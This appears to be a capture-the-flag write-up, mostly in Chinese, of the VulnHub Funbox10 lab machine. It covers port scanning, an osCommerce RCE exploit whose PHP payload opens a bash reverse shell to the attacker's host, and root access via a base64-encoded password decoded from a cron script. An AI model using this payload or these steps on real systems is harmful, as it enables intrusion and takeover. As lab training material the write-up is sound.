---
date: 2023-07-23T22:13:07+08:00
title : 'VulnHub-Funbox10'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.93 scan initiated Sun Jul 23 10:17:11 2023 as: nmap -sT -sC -O -A -sV -p22,25,80,110,143 -o nmap_detail.txt 192.168.56.103

PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 a235c49087204eb2597819dada8bc6ed (RSA)
|   256 557ca999351b0ec1ff5d12a21c707b84 (ECDSA)
|_  256 209769f08fe0c907eeb04f02fb9bca0c (ED25519)
25/tcp  open  smtp    Postfix smtpd
| ssl-cert: Subject: commonName=funbox10
| Not valid before: 2021-06-24T17:27:09
|_Not valid after:  2031-06-22T17:27:09
|_ssl-date: TLS randomness does not represent time
|_smtp-commands: funbox10, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN
80/tcp  open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Khronos 2.0 - Slides
|_http-server-header: Apache/2.4.18 (Ubuntu)
110/tcp open  pop3    Dovecot pop3d
|_pop3-capabilities: AUTH-RESP-CODE CAPA SASL PIPELINING RESP-CODES TOP UIDL
143/tcp open  imap    Dovecot imapd
|_imap-capabilities: Pre-login have IMAP4rev1 SASL-IR LITERAL+ post-login more listed capabilities OK ENABLE LOGIN-REFERRALS ID IDLE LOGINDISABLEDA0001
MAC Address: 08:00:27:F0:93:75 (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.9
Network Distance: 1 hop
Service Info: Host:  funbox10; OS: Linux; CPE: cpe:/o:linux:linux_kernel

gobuster dir -u http://192.168.56.103/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
/images               (Status: 301) [Size: 317] [--> http://192.168.56.103/images/]
/catalog              (Status: 301) [Size: 318] [--> http://192.168.56.103/catalog/]
/css                  (Status: 301) [Size: 314] [--> http://192.168.56.103/css/]
/js                   (Status: 301) [Size: 313] [--> http://192.168.56.103/js/]
/server-status        (Status: 403) [Size: 279]
```

WEB渗透：

进入http://192.168.56.103/catalog

用searchsploit 成功找到osCommerce 2.3.4.1 Remote Code Execution

经过修改.py文件中的内容：

```text
base_url = "http://192.168.56.103/catalog/"
target_url = "http://192.168.56.103/catalog/install/install.php?step=4"

payload = '\');'
payload += "shell_exec('bash -c \"bash -i >& /dev/tcp/192.168.56.102/1234 0>&1\"');"    # this is where you enter you PHP payload
payload += '/*'
```

python执行后，用nc监听打开链接成功获得www-data用户的初始shell。

提权：

然后用pspy64,linpeas工具进行进程和文件信息读取，寻找提权方式（网络传输到/tmp下执行）

找到了40049.c，40611.c，45010.c等提权脚本，执行后均无果，因为靶机中的c语言环境非常差

通过pspy64观察到一个/usr/share/doc/examples/cron.sh奇怪进程持续启动

locate定位，cat读取

里面有base64特征的字符，进行解码

```text
#echo 'LXUgcm9vdCAtcCByZnZiZ3QhIQ==' |  base64 -d
-u root -p rfvbgt!!
```

靶机中有python环境，进行shell升级，之后su，输入密码，成功提权

```text
cat root.txt
  _____            _
 |  ___|   _ _ __ | |__   _____  ___
 | |_ | | | | '_ \| '_ \ / _ \ \/ (_)
 |  _|| |_| | | | | |_) | (_) >  < _
 |_|   \__,_|_| |_|_.__/ \___/_/\_(_)
  _   _           _                             _                   _   _               _
 | | | |_ __   __| | ___ _ __    ___ ___  _ __ | |_ _ __ _   _  ___| |_(_) ___  _ __   | |
 | | | | '_ \ / _` |/ _ \ '__|  / __/ _ \| '_ \| __| '__| | | |/ __| __| |/ _ \| '_ \  | |
 | |_| | | | | (_| |  __/ |    | (_| (_) | | | | |_| |  | |_| | (__| |_| | (_) | | | | |_|
  \___/|_| |_|\__,_|\___|_|     \___\___/|_| |_|\__|_|   \__,_|\___|\__|_|\___/|_| |_| (_)


You did it !!!
I look forward to see this on Twitter: @0815R2d2
```
